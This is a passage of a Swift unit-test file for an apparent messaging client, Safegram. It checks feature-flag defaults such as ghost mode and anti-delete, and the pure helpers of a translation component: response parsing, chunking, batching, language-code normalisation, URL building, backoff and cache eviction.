        XCTAssertEqual(cfg.isAntiDeleteEnabled, allowed)
        XCTAssertEqual(cfg.isEditHistoryEnabled, allowed)
        XCTAssertEqual(cfg.isSaveViewOnceEnabled, allowed)
        XCTAssertEqual(cfg.isGhostModeEnabled, allowed)
        // Enabling ghost mode also activates it; hide-read defaults to on
        XCTAssertEqual(cfg.isGhostModeActive, allowed)
        XCTAssertEqual(cfg.isHideRead, allowed)
        XCTAssertEqual(cfg.isHideOnline, allowed)

        cfg.isGhostModeActive = false
        XCTAssertFalse(cfg.isHideRead)

        // Anti-phishing shields are always on and cannot be switched off
        XCTAssertTrue(cfg.isIosProfileShieldEnabled)
        XCTAssertTrue(cfg.isOtpProtectionEnabled)
        XCTAssertTrue(cfg.isAutoMarkReadOnReplyEnabled)
        // Ghost Mode hides online by default; off when Ghost Mode is not active
        XCTAssertFalse(cfg.isHideOnline)
    }
}

/// `SafegramTranslator`'s pure parts: the response parser, chunking and batch splitting. No network.
final class SafegramTranslatorTests: XCTestCase {

    func testParseResponseConcatenatesSegmentsAndReadsDetectedLanguage() {
        let json = "[[[\"Hello \",\"Salom \",null,null,10],[\"world\",\"dunyo\",null,null,10]],null,\"uz\",null,null,null,1.0]"
        let parsed = SafegramTranslator.parseResponse(Data(json.utf8))
        XCTAssertEqual(parsed, SafegramTranslator.ParsedResponse(text: "Hello world", detectedSourceLanguage: "uz"))
    }

    func testParseResponseSkipsSegmentsWithoutText() {
        let json = "[[[\"One\",\"Bir\"],[null,null,\"x\"],[\"Two\",\"Ikki\"]],null,\"uz\"]"
        XCTAssertEqual(SafegramTranslator.parseResponse(Data(json.utf8))?.text, "OneTwo")
    }

    func testParseResponseRejectsUnexpectedJson() {
        XCTAssertNil(SafegramTranslator.parseResponse(Data("{\"a\":1}".utf8)))
        XCTAssertNil(SafegramTranslator.parseResponse(Data("[null,null,\"en\"]".utf8)))
        XCTAssertNil(SafegramTranslator.parseResponse(Data("not json".utf8)))
    }

    func testSplitWhitespaceKeepsSurroundingWhitespace() {
        let parts = SafegramTranslator.splitWhitespace("\n  Salom dunyo \n")
        XCTAssertEqual(parts, SafegramTranslator.WhitespaceParts(leading: "\n  ", core: "Salom dunyo", trailing: " \n"))
        XCTAssertEqual(SafegramTranslator.splitWhitespace(" \n ").core, "")
    }

    func testSplitIntoChunksPrefersNewlines() {
        let text = "aaaaaaaaaa\nbbbbbbbbbb\ncccccccccc"
        let chunks = SafegramTranslator.splitIntoChunks(text, maxEncodedLength: 25)
        XCTAssertEqual(chunks, ["aaaaaaaaaa\n", "bbbbbbbbbb\ncccccccccc"])
        XCTAssertEqual(chunks.joined(), text)
        for chunk in chunks {
            XCTAssertLessThanOrEqual(SafegramTranslator.percentEncode(chunk).count, 25)
        }
    }

    func testSplitIntoChunksFallsBackToSpacesThenHardCuts() {
        XCTAssertEqual(SafegramTranslator.splitIntoChunks("one two three", maxEncodedLength: 9), ["one ", "two ", "three"])
        XCTAssertEqual(SafegramTranslator.splitIntoChunks("abcdefghij", maxEncodedLength: 4), ["abcd", "efgh", "ij"])
        XCTAssertEqual(SafegramTranslator.splitIntoChunks("short", maxEncodedLength: 5000), ["short"])
        XCTAssertEqual(SafegramTranslator.splitIntoChunks("", maxEncodedLength: 5000), [])
    }

    func testSplitIntoChunksCountsEncodedLength() {
        // Each Cyrillic letter is two UTF-8 bytes, six characters percent-encoded.
        XCTAssertEqual(SafegramTranslator.splitIntoChunks("привет", maxEncodedLength: 12), ["пр", "ив", "ет"])
    }

    func testBatchGroups() {
        XCTAssertEqual(SafegramTranslator.batchGroups(["a", "b", "c\nd", "e"], maxEncodedLength: 100, maxItemCount: 50), [[0, 1], [2], [3]])
        XCTAssertEqual(SafegramTranslator.batchGroups(["aaaa", "bbbb", "cccc"], maxEncodedLength: 11, maxItemCount: 50), [[0, 1], [2]])
        XCTAssertEqual(SafegramTranslator.batchGroups(["a", "b", "c"], maxEncodedLength: 100, maxItemCount: 2), [[0, 1], [2]])
        XCTAssertEqual(SafegramTranslator.batchGroups(["toolongtext", "a"], maxEncodedLength: 5, maxItemCount: 50), [[0], [1]])
    }

    func testSplitBatchResult() {
        XCTAssertEqual(SafegramTranslator.splitBatchResult("Hi \nBye", expectedCount: 2), ["Hi", "Bye"])
        XCTAssertNil(SafegramTranslator.splitBatchResult("Hi\nBye", expectedCount: 3))
        XCTAssertNil(SafegramTranslator.splitBatchResult("Hi\n\nBye", expectedCount: 2))
    }

    func testLanguageNormalization() {
        XCTAssertEqual(SafegramTranslator.normalizedLanguageCode("pt-BR"), "pt")
        XCTAssertEqual(SafegramTranslator.normalizedLanguageCode("zh_CN"), "zh")
        XCTAssertEqual(SafegramTranslator.normalizedLanguageCode("nb"), "no")
        XCTAssertEqual(SafegramTranslator.normalizedLanguageCode("en-raw"), "en")
        XCTAssertNil(SafegramTranslator.normalizedLanguageCode("und"))
        XCTAssertNil(SafegramTranslator.normalizedLanguageCode(""))
        XCTAssertEqual(SafegramTranslator.normalizedSourceLanguage(nil), "auto")
        XCTAssertEqual(SafegramTranslator.normalizedSourceLanguage("RU"), "ru")
        XCTAssertEqual(SafegramTranslator.normalizedTargetLanguage("uk"), "uk")
        XCTAssertFalse(SafegramTranslator.normalizedTargetLanguage("").isEmpty)
    }

    func testRequestURLAndCacheKey() {
        let url = SafegramTranslator.requestURL(text: "Hello world\n&", sourceLanguage: "auto", targetLanguage: "uz")
        XCTAssertEqual(url?.absoluteString, "https://translate.googleapis.com/translate_a/single?client=gtx&sl=auto&tl=uz&dt=t&q=Hello%20world%0A%26")

        let key = SafegramTranslator.cacheKey(sourceLanguage: "auto", targetLanguage: "uz", text: "Hello")
        XCTAssertTrue(key.hasPrefix("auto|uz|"))
        XCTAssertEqual(key.count, "auto|uz|".count + 64)
        XCTAssertNotEqual(key, SafegramTranslator.cacheKey(sourceLanguage: "auto", targetLanguage: "ru", text: "Hello"))
        XCTAssertNotEqual(key, SafegramTranslator.cacheKey(sourceLanguage: "auto", targetLanguage: "uz", text: "Hello!"))
    }

    func testBackoffDoublesUpToThirtyMinutes() {
        XCTAssertEqual(SafegramTranslator.nextBackoffInterval(after: 60.0), 120.0)
        XCTAssertEqual(SafegramTranslator.nextBackoffInterval(after: 1200.0), 1800.0)
        XCTAssertEqual(SafegramTranslator.nextBackoffInterval(after: 1800.0), 1800.0)
    }

    func testKeysToEvictDropsLeastRecentlyUsed() {
        let timestamps: [String: TimeInterval] = ["a": 3.0, "b": 1.0, "c": 2.0, "d": 4.0]
        XCTAssertEqual(SafegramTranslator.keysToEvict(timestamps: timestamps, capacity: 2), ["b", "c"])
        XCTAssertEqual(SafegramTranslator.keysToEvict(timestamps: timestamps, capacity: 4), [])
    }
}
